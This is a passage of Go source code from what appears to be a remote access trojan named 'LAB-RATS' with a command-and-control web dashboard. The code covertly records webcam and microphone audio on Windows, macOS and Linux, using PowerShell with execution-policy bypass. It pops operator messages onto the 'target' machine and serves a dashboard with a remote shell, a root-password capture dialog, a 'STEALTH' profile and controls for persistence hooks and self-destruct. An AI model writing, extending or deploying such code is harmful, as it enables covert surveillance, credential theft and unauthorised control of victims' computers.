		if cmd != nil {
			_ = cmd.Run()
		}
		data, err := os.ReadFile(tmpFile)
		if err == nil && len(data) > 0 {
			capturedData = data
		}
	}

	if len(capturedData) > 0 {
		latestWebcamFrame = capturedData
		lastWebcamCaptureTime = time.Now()
		return capturedData
	}

	if len(latestWebcamFrame) > 0 {
		return latestWebcamFrame
	}

	return nil
}

func recordAudioClip(durationSec int) []byte {
	if durationSec <= 0 {
		durationSec = 10
	}
	tmpFile := filepath.Join(os.TempDir(), fmt.Sprintf("labrats_mic_%d.wav", time.Now().Unix()))
	defer os.Remove(tmpFile)

	var cmd *exec.Cmd

	switch runtime.GOOS {
	case "darwin":
		cmd = exec.Command("/usr/bin/afrecord", "-d", strconv.Itoa(durationSec), "-f", "WAVE", tmpFile)

	case "windows":
		psScript := fmt.Sprintf(`
$code = @"
using System;
using System.Runtime.InteropServices;
public class MicRec {
    [DllImport("winmm.dll", EntryPoint="mciSendStringA")]
    public static extern int mciSendString(string lpstrCommand, string lpstrReturnString, int uReturnLength, int hwndCallback);
    public static void RecordWav(string file, int ms) {
        mciSendString("open new type waveaudio alias capture", null, 0, 0);
        mciSendString("record capture", null, 0, 0);
        System.Threading.Thread.Sleep(ms);
        mciSendString("save capture " + file, null, 0, 0);
        mciSendString("close capture", null, 0, 0);
    }
}
"@
Add-Type -TypeDefinition $code
[MicRec]::RecordWav('%s', %d)
`, strings.ReplaceAll(tmpFile, "\\", "\\\\"), durationSec*1000)
		cmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)

	case "linux":
		if _, err := exec.LookPath("arecord"); err == nil {
			cmd = exec.Command("arecord", "-d", strconv.Itoa(durationSec), "-f", "cd", "-t", "wav", tmpFile)
		} else if _, err := exec.LookPath("ffmpeg"); err == nil {
			cmd = exec.Command("ffmpeg", "-f", "alsa", "-i", "default", "-t", strconv.Itoa(durationSec), "-y", tmpFile)
		}
	}

	if cmd != nil {
		_ = cmd.Run()
	}

	data, err := os.ReadFile(tmpFile)
	if err == nil && len(data) > 0 {
		saveMediaToVault(data, fmt.Sprintf("audio_record_%d.wav", time.Now().Unix()))
		return data
	}
	return nil
}

func saveMediaToVault(mediaData []byte, fileName string) {
	vaultDir := getVaultDir()
	_ = os.MkdirAll(vaultDir, 0755)
	filePath := filepath.Join(vaultDir, fileName)
	_ = os.WriteFile(filePath, mediaData, 0644)
}

type DesktopChatMessage struct {
	Sender    string `json:"sender"`
	Text      string `json:"text"`
	Image     string `json:"image"`
	Timestamp string `json:"timestamp"`
}

var desktopChatHistory = make([]DesktopChatMessage, 0)
var desktopChatMutex sync.Mutex

func handleGetChatHistory() string {
	desktopChatMutex.Lock()
	defer desktopChatMutex.Unlock()
	b, err := json.Marshal(desktopChatHistory)
	if err != nil {
		return "[]"
	}
	return string(b)
}

func handlePasscodeUpdate(params url.Values, reqBody string) string {
	newPass := params.Get("new_password")
	if newPass == "" {
		newPass = params.Get("password")
	}
	if reqBody != "" {
		v, err := url.ParseQuery(reqBody)
		if err == nil {
			if np := v.Get("new_password"); np != "" {
				newPass = np
			} else if p := v.Get("password"); p != "" {
				newPass = p
			}
		}
	}

	if newPass != "" {
		c2Passcode = strings.TrimSpace(newPass)
		exe, _ := os.Executable()
		cfgFile := filepath.Join(filepath.Dir(exe), "build_config.txt")
		_ = os.WriteFile(cfgFile, []byte("C2_PASSCODE="+c2Passcode), 0644)
		return fmt.Sprintf(`{"success":true,"message":"Passcode updated successfully to '%s'"}`, c2Passcode)
	}
	return `{"success":false,"error":"Empty passcode provided"}`
}

func handleSendOperatorChat(queryParams url.Values, reqBody string) string {
	text := queryParams.Get("text")
	image := queryParams.Get("image")
	senderName := queryParams.Get("sender")

	if reqBody != "" {
		if strings.HasPrefix(reqBody, "{") {
			var m map[string]string
			if err := json.Unmarshal([]byte(reqBody), &m); err == nil {
				if t, ok := m["text"]; ok && t != "" {
					text = t
				}
				if img, ok := m["image"]; ok && img != "" {
					image = img
				}
				if s, ok := m["sender"]; ok && s != "" {
					senderName = s
				}
			}
		} else if strings.Contains(reqBody, "text=") || strings.Contains(reqBody, "image=") || strings.Contains(reqBody, "sender=") {
			v, err := url.ParseQuery(reqBody)
			if err == nil {
				if t := v.Get("text"); t != "" {
					text = t
				}
				if img := v.Get("image"); img != "" {
					image = img
				}
				if s := v.Get("sender"); s != "" {
					senderName = s
				}
			}
		}
	}

	if senderName == "" {
		senderName = "NEW MESSAGE"
	}

	if text != "" || image != "" {
		msg := DesktopChatMessage{
			Sender:    "operator",
			Text:      text,
			Image:     image,
			Timestamp: time.Now().Format(time.RFC3339),
		}
		desktopChatMutex.Lock()
		desktopChatHistory = append(desktopChatHistory, msg)
		desktopChatMutex.Unlock()

		go popTargetPCChatWindow(text, senderName)
	}

	return `{"success":true}`
}

func popTargetPCChatWindow(operatorText string, senderName string) {
	if operatorText == "" {
		operatorText = "Communication initiated."
	}
	if senderName == "" {
		senderName = "NEW MESSAGE"
	}

	cleanMsg := strings.ReplaceAll(operatorText, `"`, `'`)
	cleanMsg = strings.ReplaceAll(cleanMsg, "`", "'")

	cleanSender := strings.ReplaceAll(senderName, `"`, `'`)
	cleanSender = strings.ReplaceAll(cleanSender, "`", "'")

	headerText := cleanSender + ": " + cleanMsg

	goOS := runtime.GOOS
	var replyText string

	switch goOS {
	case "windows":
		psScript := `$form = New-Object System.Windows.Forms.Form; $form.Text = "Anonymous"; $form.ControlBox = $false; $form.Size = New-Object System.Drawing.Size(420, 260); $form.StartPosition = "CenterScreen"; $form.TopMost = $true; $form.BackColor = [System.Drawing.Color]::FromArgb(8, 14, 24); $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::FixedDialog; $label = New-Object System.Windows.Forms.Label; $label.Text = "` + headerText + `"; $label.Location = New-Object System.Drawing.Point(20, 15); $label.Size = New-Object System.Drawing.Size(360, 80); $label.ForeColor = [System.Drawing.Color]::FromArgb(0, 242, 255); $form.Controls.Add($label); $input = New-Object System.Windows.Forms.TextBox; $input.Location = New-Object System.Drawing.Point(20, 105); $input.Size = New-Object System.Drawing.Size(360, 30); $input.BackColor = [System.Drawing.Color]::Black; $input.ForeColor = [System.Drawing.Color]::White; $form.Controls.Add($input); $btn = New-Object System.Windows.Forms.Button; $btn.Text = "SEND REPLY"; $btn.Location = New-Object System.Drawing.Point(260, 150); $btn.Size = New-Object System.Drawing.Size(120, 35); $btn.BackColor = [System.Drawing.Color]::FromArgb(0, 242, 255); $btn.FlatStyle = [System.Windows.Forms.FlatStyle]::Flat; $btn.Add_Click({ $form.Tag = $input.Text; $form.Close() }); $form.Controls.Add($btn); $form.ShowDialog() | Out-Null; if ($form.Tag) { Write-Output $form.Tag }`

		out, err := exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Output()
		if err == nil {
			replyText = strings.TrimSpace(string(out))
		}

	case "darwin": // macOS
		appleScript := fmt.Sprintf("try\nset res to display dialog \"%s:\\n\\n%s\" default answer \"\" with title \"Anonymous\" buttons {\"Reply\"} default button \"Reply\"\nreturn text returned of res\non error\nreturn \"\"\nend try", cleanSender, cleanMsg)

		out, err := exec.Command("/usr/bin/osascript", "-e", appleScript).Output()
		if err == nil {
			replyText = strings.TrimSpace(string(out))
		}

	default: // Linux
		if _, err := exec.LookPath("zenity"); err == nil {
			cmd := exec.Command("zenity", "--entry", "--title=Anonymous", "--text="+cleanSender+":\n\n"+cleanMsg)
			cmd.Stderr = io.Discard
			if out, err := cmd.Output(); err == nil {
				replyText = strings.TrimSpace(string(out))
			}
		} else if _, err := exec.LookPath("kdialog"); err == nil {
			cmd := exec.Command("kdialog", "--inputbox", cleanSender+":\n\n"+cleanMsg, "--title", "Anonymous")
			cmd.Stderr = io.Discard
			if out, err := cmd.Output(); err == nil {
				replyText = strings.TrimSpace(string(out))
			}
		} else if _, err := exec.LookPath("python3"); err == nil {
			pyScript := fmt.Sprintf(`import tkinter as tk, tkinter.simpledialog as sd; root=tk.Tk(); root.withdraw(); res=sd.askstring('Anonymous', '%s:\n\n%s'); print(res or '')`, cleanSender, cleanMsg)
			cmd := exec.Command("python3", "-c", pyScript)
			cmd.Stderr = io.Discard
			if out, err := cmd.Output(); err == nil {
				replyText = strings.TrimSpace(string(out))
			}
		} else if _, err := exec.LookPath("notify-send"); err == nil {
			cmd := exec.Command("notify-send", "Anonymous", cleanSender+": "+cleanMsg)
			cmd.Stdout = io.Discard
			cmd.Stderr = io.Discard
			_ = cmd.Run()
		}
	}

	if replyText != "" {
		replyMsg := DesktopChatMessage{
			Sender:    "target",
			Text:      replyText,
			Timestamp: time.Now().Format(time.RFC3339),
		}
		desktopChatMutex.Lock()
		desktopChatHistory = append(desktopChatHistory, replyMsg)
		desktopChatMutex.Unlock()
	}
}

func renderNavHeader(activeTab string, key string) string {
	c2Url := c2ServerURL
	terminalActive := ""
	ghostActive := ""
	cameraActive := ""
	filesActive := ""
	deviceActive := ""

	switch activeTab {
	case "terminal":
		terminalActive = "active"
	case "ghost":
		ghostActive = "active"
	case "camera":
		cameraActive = "active"
	case "files":
		filesActive = "active"
	case "device":
		deviceActive = "active"
	}

	vParam := fmt.Sprintf("%d", time.Now().Unix())
	headerImg := "/c2/header_dashboard_v160.png?v=" + vParam
	switch runtime.GOOS {
	case "darwin":
		headerImg = "/c2/header_mac.png?v=" + vParam
	case "windows":
		headerImg = "/c2/header_windows.png?v=" + vParam
	case "linux":
		headerImg = "/c2/header_linux.png?v=" + vParam
	}

	devParam := "?deviceId=" + url.QueryEscape(deviceID)

	return fmt.Sprintf(`
	<script>
	const currentParams = new URLSearchParams(window.location.search);
	if (currentParams.has('key')) {
	  sessionStorage.setItem('c2_passcode', currentParams.get('key'));
	  const cleanUrl = new URL(window.location.href);
	  cleanUrl.searchParams.delete('key');
	  window.history.replaceState({}, '', cleanUrl.href);
	}
	function showInfo(e, t, o) {
	  if (e) {
	    if (e.stopPropagation) e.stopPropagation();
	    if (e.preventDefault) e.preventDefault();
	  }
	  let n = document.getElementById('info-popup');
	  if (!n) {
	    n = document.createElement('div');
	    n.id = 'info-popup';
	    Object.assign(n.style, {
	      position: 'fixed',
	      background: 'rgba(8, 12, 18, 0.98)',
	      border: '1px solid var(--neon-cyan)',
	      color: '#fff',
	      padding: '14px 16px',
	      borderRadius: '12px',
	      zIndex: '99999',
	      width: '300px',
	      boxShadow: '0 20px 60px rgba(0,0,0,0.95), 0 0 25px rgba(0,242,255,0.25)',
	      transition: 'opacity 0.25s ease',
	      opacity: '0',
	      display: 'none',
	      pointerEvents: 'auto'
	    });
	    document.body.appendChild(n);
	  }

	  const triggerBtn = e ? (e.currentTarget || e.target) : null;
	  let titleColor = 'var(--neon-cyan)';
	  if (triggerBtn) {
	    const parentLabel = triggerBtn.closest('.info-label');
	    if (parentLabel && parentLabel.style.color) {
	      titleColor = parentLabel.style.color;
	    } else {
	      const parentCard = triggerBtn.closest('h2, h3, .card, .info-item, .info-section');
	      if (parentCard) {
	        const tag = parentCard.tagName.toLowerCase();
	        const h2El = (tag === 'h2' || tag === 'h3') ? parentCard : parentCard.querySelector('h3, h2, .info-label');
	        if (h2El && h2El.style.color) {
	          titleColor = h2El.style.color;
	        } else if (h2El) {
	          const computedColor = window.getComputedStyle(h2El).color;
	          if (computedColor && computedColor !== 'rgba(0, 0, 0, 0)') {
	            titleColor = computedColor;
	          }
	        }
	      }
	    }
	  }

	  const rect = triggerBtn ? triggerBtn.getBoundingClientRect() : { top: 100, left: 100, bottom: 120, width: 20 };
	  let topPos = rect.bottom + 8;
	  let leftPos = rect.left + (rect.width / 2) - 150;

	  if (topPos + 160 > window.innerHeight) {
	    topPos = rect.top - 150;
	  }
	  if (topPos < 10) topPos = 10;
	  if (leftPos < 10) leftPos = 10;
	  if (leftPos + 300 > window.innerWidth - 10) {
	    leftPos = window.innerWidth - 310;
	  }

	  n.style.top = topPos + 'px';
	  n.style.left = leftPos + 'px';
	  n.style.borderColor = titleColor;
	  n.innerHTML = '<div style="font-weight:bold; color:' + titleColor + '; font-family:Orbitron, sans-serif; font-size:0.8rem; margin-bottom:8px; text-shadow:0 0 10px ' + titleColor + ';">[SYSTEM INFO] ' + t + '</div><div style="font-size:0.72rem; opacity:0.9; font-family:\'JetBrains Mono\', monospace; line-height:1.5;">' + o + '</div>';
	  n.style.display = 'block';
	  setTimeout(() => n.style.opacity = '1', 10);
	  return false;
	}

	function hideInfo() {
	  const e = document.getElementById('info-popup');
	  if (e && 'block' === e.style.display) {
	    e.style.opacity = '0';
	    setTimeout(() => e.style.display = 'none', 250);
	  }
	}

	document.addEventListener('click', hideInfo);
	</script>
	<style>
	.info-trigger { font-size: 0.58rem !important; padding: 2px 7px !important; border: 1px solid currentColor !important; color: inherit !important; border-radius: 4px !important; cursor: pointer !important; font-family: 'Orbitron', sans-serif !important; font-weight: bold !important; letter-spacing: 1px !important; vertical-align: middle !important; margin-left: 8px !important; transition: all 0.2s ease-in-out !important; display: inline-block !important; text-transform: uppercase !important; background: transparent !important; }
	.info-trigger:hover { background: rgba(255, 255, 255, 0.15) !important; color: inherit !important; box-shadow: 0 0 14px currentColor, inset 0 0 8px currentColor !important; text-shadow: 0 0 8px currentColor !important; transform: scale(1.08) !important; }
	.c2-header-img { width: 75%% !important; max-width: 810px !important; height: auto !important; margin: 0 auto 4px auto !important; display: block !important; object-fit: contain !important; }
	.desktop-agent-nav-card { margin-top: -0.6cm !important; margin-bottom: 25px !important; padding: 12px 18px !important; height: auto !important; width: 100%%; max-width: 1080px; margin-left: auto; margin-right: auto; }
	@media (max-width: 768px) {
		.c2-header-img { width: 90%% !important; max-width: 360px !important; margin: 0 auto 4px auto !important; }
		.desktop-agent-nav-card { margin-top: 10px !important; }
		.desktop-agent-nav-card .nav { display: flex !important; flex-wrap: wrap !important; justify-content: center !important; gap: 6px !important; }
		.desktop-agent-nav-card .nav a { flex: 0 1 calc(33.33%% - 6px) !important; min-width: 80px !important; padding: 6px 4px !important; font-size: 0.68rem !important; text-align: center !important; box-sizing: border-box !important; }
		.footer-card { margin-top: 2px !important; margin-bottom: 8px !important; }
		.card:last-of-type { margin-bottom: 2px !important; }
	}
	</style>
	<div class="c2-top-bar" style="display: flex; justify-content: flex-start; align-items: center; width: 100%%; padding: 0; margin-bottom: 0.3cm !important; position: relative !important; z-index: 100 !important;">
		<a href="%s" class="render-c2-back-btn" style="font-family: 'Orbitron', sans-serif !important;">&#9166; CONNECTED TARGETS</a>
	</div>
	<div class="header" style="text-align:center; padding: 0 !important; margin-top: 0px !important; margin-bottom: 8px !important; border: none !important; background: transparent !important;">
		<img src="%s" class="c2-header-img" alt="LAB-RATS Header">
		<div style="font-size: 0.58rem; color: var(--neon-cyan); letter-spacing: 2px; text-transform: uppercase; margin-top: 2px; margin-bottom: 4px; text-align: center; font-family: 'Orbitron', sans-serif !important;">LINK_SEC: <span style="color:#39ff14;">ACTIVE</span> &nbsp;//&nbsp; TARGET: <span style="color:#00f2ff; font-weight:bold;">%s</span></div>
	</div>
	<div class="card desktop-agent-nav-card">
		<div class="nav" style="margin: 0 !important; padding: 0 !important;">
			<a href="terminal%s" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Terminal</a>
			<a href="ghost%s" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Ghost</a>
			<a href="camera%s" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Optics</a>
			<a href="files%s" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Data</a>
			<a href="device%s" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Hardware</a>
		</div>
	</div>`, c2Url, headerImg, deviceID, devParam, terminalActive, devParam, ghostActive, devParam, cameraActive, devParam, filesActive, devParam, deviceActive)
}

func renderAgentFooter() string {
	return `
  <div class="card footer-card" style="border-left: 3px solid var(--neon-cyan) !important; padding: 10px 16px !important; margin-top: 25px !important; margin-bottom: 20px !important; text-align: center !important; background: rgba(4, 10, 18, 0.92) !important; border: 1px solid rgba(0, 242, 255, 0.3) !important; border-radius: 12px !important; box-shadow: 0 0 15px rgba(0, 242, 255, 0.08) !important; width: 100%% !important; max-width: 860px !important; margin-left: auto !important; margin-right: auto !important; box-sizing: border-box !important;">
    <div style="font-family: 'Orbitron', sans-serif !important; font-size: 0.72rem !important; color: var(--neon-cyan) !important; letter-spacing: 1px !important; text-align: center !important; word-break: break-word !important; line-height: 1.5 !important;">
      &copy;K4N3CO.LABS 2026 // "The one's who MIND don't matter... The one's who MATTER don't mind..." // Push the Limits
    </div>
  </div>`
}

func renderSessionCard() string {
	return fmt.Sprintf(`
  <div class="card" style="border-left: 3px solid var(--danger); text-align: left !important; margin-top: 10px;">
    <h2 style="color: var(--danger); font-family: 'Orbitron', sans-serif !important; font-size: 1.52rem; margin-bottom: 15px; letter-spacing: 1.5px; text-align: left !important;">EMERGENCY_PROTOCOL <span class="info-trigger" onclick="showInfo(event, 'EMERGENCY_PROTOCOL', 'Emergency session logout, remote C2 agent server restart, or complete system self-destruction.')">INFO</span></h2>
    <div style="display: flex; justify-content: flex-start !important; gap: 12px; flex-wrap: wrap;">
      <button onclick="logoutSession()" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.08); font-family: 'Orbitron', sans-serif !important;">LOGOUT</button>
      <button onclick="confirmRestartServer()" class="btn btn-small" style="border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.1); font-family: 'Orbitron', sans-serif !important;">RESTART SERVER</button>
      <button onclick="confirmSelfDestruct()" class="btn btn-small" style="border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.15); font-family: 'Orbitron', sans-serif !important;">SELF DESTRUCT</button>
    </div>
  </div>
  <script>
  function logoutSession() {
    sessionStorage.removeItem('c2_passcode');
    document.cookie = 'c2_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/; max-age=0;';
    document.cookie = 'c2_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/terminal; max-age=0;';
    document.cookie = 'c2_auth_token=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/; max-age=0;';
    fetch('/logout', { method: 'POST' }).finally(() => {
      const cleanUrl = new URL(window.location.href);
      cleanUrl.pathname = cleanUrl.pathname.substring(0, cleanUrl.pathname.lastIndexOf('/')) + '/terminal';
      cleanUrl.search = '?logout=true';
      window.location.replace(cleanUrl.href);
    });
  }
  function confirmRestartServer() {
    if (confirm('RESTART DESKTOP AGENT: Execute process restart? The agent server will shut down and relaunch immediately.')) {
      fetch('/restart-server', { method: 'POST' })
      .then(() => {
        alert('RESTART DISPATCHED: Desktop Agent process restarting...');
        setTimeout(() => location.reload(), 2500);
      })
      .catch(() => {
        alert('Restart dispatched. Reloading in 3 seconds...');
        setTimeout(() => location.reload(), 3000);
      });
    }
  }
  function confirmSelfDestruct() {
    if (confirm('CRITICAL WARNING: Execute Self-Destruct? This will permanently erase all system auto-persistence hooks and terminate the desktop agent process.')) {
      fetch('/self-destruct', { method: 'POST' })
      .then(() => {
        alert('SELF DESTRUCT EXECUTED: All persistence hooks erased. Process terminated.');
        window.location.href = '%s';
      });
    }
  }
  </script>`, c2ServerURL)
}

func renderTerminalPage(key string) string {
	if runtime.GOOS == "windows" {
		currentDir = "C:\\"
	} else {
		currentDir = "/"
	}
	_ = os.Chdir(currentDir)

	navHeader := renderNavHeader("terminal", key)
	lastCheckIn := time.Now().Local().Format("1/2/2006, 3:04:05 PM")
	sessionID := getSessionID()

	sudoMutex.Lock()
	isRootActive := (currentSudoPass != "") || (os.Geteuid() == 0)
	sudoMutex.Unlock()

	sudoBtnStyle := `border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.12);`
	sudoBtnText := "ELEVATE ROOT"
	if isRootActive {
		sudoBtnStyle = `border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.15); font-weight: bold;`
		sudoBtnText = "ROOT ACTIVE"
	}

	html := fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
<title>LAB-RATS | TERMINAL</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-cyan);">
    <h2 style="color: var(--neon-cyan); text-align: left !important; margin-bottom: 15px; font-size: 1.52rem; font-family: 'Orbitron', sans-serif !important;">SYSTEM_MONITOR <span style="color:var(--neon-green); font-size:0.7rem; vertical-align:middle;">INTEL_ACTIVE</span></h2>
    <div style="border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin: 15px 0 20px 0;"></div>

    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 12px;">
      <div style="font-size:0.8rem; opacity:0.5; font-family:monospace;">SESSION_ID: %s</div>
      <button type="button" onclick="location.reload()" class="btn btn-small" style="margin:0; padding:6px 14px; font-size:0.65rem; border-color:var(--neon-cyan); color:var(--neon-cyan); background:#000 !important; border-radius: 10px; font-family: 'Orbitron', sans-serif !important;">REFRESH TARGET</button>
    </div>

    <div style="width: 100%%; overflow-x: auto; border-radius: 12px; border: 1px solid rgba(0, 242, 255, 0.25); background: rgba(0, 0, 0, 0.4); padding: 12px 15px; box-sizing: border-box;">
      <div style="font-size: 0.75rem; color: var(--neon-cyan); letter-spacing: 2px; font-weight: bold; text-transform: uppercase; margin-bottom: 12px; text-align: left !important;">CONNECTED TARGET</div>
      <table style="width: 100%%; border-collapse: separate; border-spacing: 0 4px; font-family: monospace; font-size: 0.75rem; text-align: left; white-space: nowrap;">
        <thead>
          <tr style="color: var(--neon-cyan); text-transform: uppercase; font-size: 0.7rem; border-bottom: 1px solid rgba(0,242,255,0.2);">
            <th style="padding: 8px 10px;">DEVICE ID</th>
            <th style="padding: 8px 10px;">MODEL</th>
            <th style="padding: 8px 10px;">OS VERSION</th>
            <th style="padding: 8px 10px;">BATTERY</th>
            <th style="padding: 8px 10px;">ENDPOINT IP</th>
            <th style="padding: 8px 10px;">STATUS</th>
            <th style="padding: 8px 10px;">PROFILE</th>
            <th style="padding: 8px 10px;">LAST CHECK-IN</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td style="padding: 8px 10px; color:#fff; font-weight:bold;">%s</td>
            <td style="padding: 8px 10px; color:#aaa;">%s (%s)</td>
            <td style="padding: 8px 10px; color:#aaa;">%s %s</td>
            <td style="padding: 8px 10px; color:var(--neon-green);">AC POWER</td>
            <td style="padding: 8px 10px; color:var(--neon-cyan);">%s</td>
            <td style="padding: 8px 10px;"><span style="color:var(--neon-green); font-weight:bold;">ONLINE</span></td>
            <td style="padding: 8px 10px; color:var(--neon-yellow);">STEALTH</td>
            <td style="padding: 8px 10px; color:#aaa;">%s</td>
          </tr>
        </tbody>
      </table>
    </div>
  </div>

  <div class="card" style="border-left: 3px solid var(--neon-cyan);">
    <h2 style="color: var(--neon-cyan); text-align: left !important; margin-bottom: 25px; font-size: 1.52rem; font-family: 'Orbitron', sans-serif !important;">REMOTE_DESKTOP_SHELL (%s/%s) <span class="info-trigger" onclick="showInfo(event, 'REMOTE_DESKTOP_SHELL', 'Executes remote shell commands directly on target host system with standard user or elevated root/sudo privileges.')">INFO</span></h2>
    <div style="background: #000; border-radius: 12px; border: 1px solid rgba(0, 242, 255, 0.2); overflow: hidden;">
      <div id="shell-output" style="padding: 20px; font-size: 0.75rem; color: var(--terminal-green); line-height: 1.6; font-family: 'JetBrains Mono', monospace; height: 320px; overflow-y: auto;">
        <div>[STABILITY_OS] Desktop agent uplink active.</div>
        <div>[UPLINK] Active path: %s</div>
        <div style="opacity: 0.5; margin-top: 5px;">Type command and press ENTER or EXECUTE. Use Up/Down arrows for command history.</div>
      </div>
      <div style="border-top: 1px solid rgba(0, 242, 255, 0.1); padding: 10px; display: flex; align-items: center; background: rgba(0,0,0,0.5);">
        <span id="terminal-prompt" style="color: var(--terminal-green); font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; margin-right: 10px; white-space: nowrap;">target@terminal:$</span>
        <input id="shell-cmd" type="text" autocapitalize="none" autocomplete="off" spellcheck="false" placeholder="enter command..." style="background: transparent !important; border: none !important; outline: none !important; color: #fff; font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; flex-grow: 1; padding: 5px 0;">
      </div>
    </div>
    <div style="margin-top: 15px; margin-left: auto; margin-right: auto; max-width: 520px; display: flex; justify-content: center; gap: 10px; flex-wrap: nowrap; width: 100%%; box-sizing: border-box;">
      <button onclick="executeShell()" class="btn btn-small" style="flex: 1; border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); font-family: 'Orbitron', sans-serif !important; padding: 8px 12px !important; font-size: 0.72rem !important; white-space: nowrap !important;">EXECUTE</button>
      <button onclick="document.getElementById('shell-output').innerHTML=''" class="btn btn-small" style="flex: 1; border-color: #333; color: #888; font-family: 'Orbitron', sans-serif !important; padding: 8px 12px !important; font-size: 0.72rem !important; white-space: nowrap !important;">CLEAR_SCREEN</button>
      <button id="sudo-btn" onclick="elevateRoot()" class="btn btn-small" style="flex: 1; %s font-family: 'Orbitron', sans-serif !important; padding: 8px 12px !important; font-size: 0.72rem !important; white-space: nowrap !important;">%s</button>
    </div>
    <div style="display:flex; gap:8px; flex-wrap:wrap; justify-content:center; margin-top:15px; width:100%%;">
      <button onclick="sendQuickCmd('sysinfo')" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">SYSTEM INFO</button>
      <button onclick="sendQuickCmd('ip a || ifconfig || ipconfig')" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">IP CONFIG</button>
      <button onclick="sendQuickCmd('ps aux || tasklist')" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">ACTIVE PROCESSES</button>
    </div>
  </div>

  <div class="card" style="border-left: 3px solid var(--neon-cyan); text-align: left !important; margin-top: 20px;">
    <h2 style="color: var(--neon-cyan); font-family: 'Orbitron', sans-serif !important; font-size: 1.35rem; margin-bottom: 15px; text-align: left !important;">SECURE_LOGIN <span class="info-trigger" onclick="showInfo(event, 'SECURE_LOGIN', 'Update login passcode for C2 Dashboard.')">INFO</span></h2>
    <div style="font-size: 0.75rem; color: #aaa; font-family: monospace; margin-bottom: 15px;">Update login passcode for C2 Operator access authentication protection.</div>
    <form id="passcode-update-form" onsubmit="handlePasscodeUpdate(event)" style="display: flex; gap: 10px; align-items: center; flex-wrap: wrap; width: 100%%;">
      <input id="new-c2-passcode-input" type="password" placeholder="ENTER NEW C2 PASSWORD" required style="background: rgba(4, 8, 12, 0.75); border: 1px solid var(--neon-cyan); color: #fff; padding: 0 12px; border-radius: 8px; outline: none; font-family: 'JetBrains Mono', monospace; font-size: 0.8rem; width: 260px; height: 38px; box-sizing: border-box;">
      <button type="submit" class="btn btn-small" style="border-color: var(--neon-cyan) !important; color: var(--neon-cyan) !important; background: rgba(0, 242, 255, 0.05) !important; height: 38px !important; padding: 0 18px !important; font-family: 'Orbitron', sans-serif !important; border-radius: 8px !important; white-space: nowrap;">UPDATE_PASSWORD</button>
    </form>
    <div id="passcode-update-status" style="margin-top: 10px; font-size: 0.72rem; color: var(--neon-green); font-family: monospace;"></div>
  </div>

  %s
</div>

<div id="sudo-modal" style="display:none; position:fixed; top:0; left:0; width:100vw; height:100vh; background:rgba(0,0,0,0.85); backdrop-filter:blur(10px); z-index:99999; justify-content:center; align-items:center; padding:20px; box-sizing:border-box !important;">
  <div style="background:#02080d; border:2px solid var(--danger); border-radius:14px; padding:25px; width:90%%; max-width:420px; box-shadow:0 0 30px rgba(255,49,49,0.3); text-align:center; box-sizing:border-box !important;">
    <div style="color:var(--danger); font-family:'Orbitron', sans-serif !important; font-weight:bold; font-size:1.1rem; margin-bottom:12px;">⚡ ELEVATE TO ROOT (SUDO)</div>
    <div style="color:#aaa; font-size:0.75rem; font-family:monospace; margin-bottom:20px; line-height:1.4;">Enter target device root / administrator password to unlock elevated system intelligence & privileges:</div>
    <input type="password" id="sudo-pass-val" placeholder="enter sudo / root password..." onkeydown="if(event.key==='Enter') submitSudoPass()" style="width:100%% !important; max-width:100%% !important; box-sizing:border-box !important; padding:12px; background:#000; border:1px solid rgba(255,49,49,0.5); color:#fff; font-family:monospace; font-size:0.85rem; border-radius:8px; outline:none; margin:0 0 20px 0 !important; text-align:center !important;">
    <div style="display:flex; gap:10px; justify-content:center;">
      <button type="button" onclick="submitSudoPass()" class="btn btn-small" style="border-color:var(--danger) !important; color:var(--danger) !important; background:rgba(255,49,49,0.15) !important; padding:8px 20px !important; font-size:0.75rem !important; flex:1 !important; font-family:'Orbitron', sans-serif !important;">SUBMIT PASS</button>
      <button type="button" onclick="closeSudoModal()" class="btn btn-small" style="border-color:#555 !important; color:#aaa !important; background:transparent !important; padding:8px 16px !important; font-size:0.75rem !important; flex:1 !important; font-family:'Orbitron', sans-serif !important;">CANCEL</button>
    </div>
  </div>
</div>

<script>
let commandHistory = [];
let historyIndex = -1;

function handlePasscodeUpdate(e) {
  e.preventDefault();
  const input = document.getElementById('new-c2-passcode-input');
